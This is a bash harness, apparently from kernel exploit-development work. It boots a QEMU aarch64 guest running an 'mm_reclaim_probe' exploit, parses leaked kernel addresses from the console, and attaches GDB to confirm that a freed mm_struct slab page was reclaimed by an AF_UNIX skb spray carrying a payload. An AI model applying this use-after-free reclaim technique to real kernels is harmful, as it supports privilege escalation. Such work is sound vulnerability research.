#!/bin/bash
# Boot the reclaim probe with a gdbstub, wait for its post-reclaim hold window,
# then attach GDB and verify -- from outside the guest -- that the freed
# mm_struct slab page is now owned by an AF_UNIX skb carrying our payload.
#
# Why one script: the hold window is the only moment the target page is
# guaranteed to still be owned by the spray, so the boot and the attach must be
# coordinated rather than issued as two independent tool calls.
#
# Why the mm/page/marker come from the console log: the probe is a non-PIE
# static binary at 0x400000, and add-symbol-file relocates it a second time so
# user-space symbol reads miss.  Parsing the one line it prints is simpler and
# does not depend on getting that relocation right.
set -u
cd "$(dirname "$0")/../.." || exit 1

NAME="${1:-reclaim-verify}"
LOG="work/logs/$NAME.log"
OUT="work/logs/$NAME.out"
rm -f "$LOG" "$OUT"

QEMU_DEBUG=1 bash scripts/run-exploit.sh exploit/build/mm_reclaim_probe "$NAME" 1200 \
    0xffffffc000000000,0xffffffc080000000 >"$OUT" 2>&1 &
QEMU_PID=$!

echo "[verify] waiting for RECLAIM_HOLD in $LOG"
for i in $(seq 1 300); do
    if grep -aq "RECLAIM_HOLD" "$LOG" 2>/dev/null; then
        echo "[verify] hold reached after ~$((i * 3))s"
        break
    fi
    # If QEMU already exited there is no point waiting out the full timeout.
    if ! kill -0 $QEMU_PID 2>/dev/null; then
        echo "[verify] QEMU exited before the hold"
        break
    fi
    sleep 3
done

if ! grep -aq "RECLAIM_HOLD" "$LOG" 2>/dev/null; then
    echo "[verify] probe never reached the hold; last markers:"
    grep -aE "^\[(probe|groom|leak|reclaim|ks)\]|MM_LEAKED|gave up" "$LOG" | tail -15
    kill $QEMU_PID 2>/dev/null
    exit 1
fi

LINE=$(grep -a "RECLAIM_HOLD" "$LOG" | tail -1)
echo "[verify] $LINE"

MM=$(echo "$LINE"     | sed -n 's/.*mm=\(0x[0-9a-f]*\).*/\1/p')
PAGE=$(echo "$LINE"   | sed -n 's/.*page=\(0x[0-9a-f]*\).*/\1/p')
MARKER=$(echo "$LINE" | sed -n 's/.*marker=\(0x[0-9a-f]*\).*/\1/p')

if [ -z "$MM" ] || [ -z "$PAGE" ] || [ -z "$MARKER" ]; then
    echo "[verify] could not parse RECLAIM_HOLD: $LINE"
    kill $QEMU_PID 2>/dev/null
    exit 1
fi

# struct page * for that linear address.
# The linear-map base must come from the kernel's own boot banner.  It is only
# 1 GiB aligned, NOT 2 GiB -- e.g. 0xffffffd4c0000000 -- so masking an address
# down to a 2 GiB boundary silently lands on the wrong base and struct page
# points at unpopulated vmemmap ("Cannot access memory" under GDB).
LINEAR_BASE=$(grep -a "memory  :" "$LOG" | tail -1 | sed -n 's/.*memory  : \(0x[0-9a-f]*\).*/\1/p')
if [ -z "$LINEAR_BASE" ]; then
    echo "[verify] cannot read the linear-map base from the boot log"
    kill $QEMU_PID 2>/dev/null
    exit 1
fi

PAGE_STRUCT=$(python3 - "$PAGE" "$LINEAR_BASE" <<'PY'
import sys
va = int(sys.argv[1], 16)
linear_base = int(sys.argv[2], 16)
# vmemmap relocates with the linear map: VMEMMAP_START = PAGE_OFFSET - 4GiB.
# The kernel's "vmemmap :" banner prints the compile-time value and is stale.
vmemmap_base = linear_base - 0x100000000
off = va - linear_base
print(hex(vmemmap_base + (off >> 12) * 64))
PY
)

echo "[verify] mm=$MM page=$PAGE marker=$MARKER page_struct=$PAGE_STRUCT"

GDB="$PWD/toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-gdb"
[ -x "$GDB" ] || GDB=gdb

echo "[verify] attaching gdb"
timeout 300 "$GDB" -q -batch \
    -ex "set \$mm=$MM" \
    -ex "set \$page_va=$PAGE" \
    -ex "set \$marker=$MARKER" \
    -ex "set \$page_struct=$PAGE_STRUCT" \
    -x work/mm-reclaim/verify-reclaim.gdb 2>&1 | tail -60

wait $QEMU_PID 2>/dev/null
echo "[verify] done"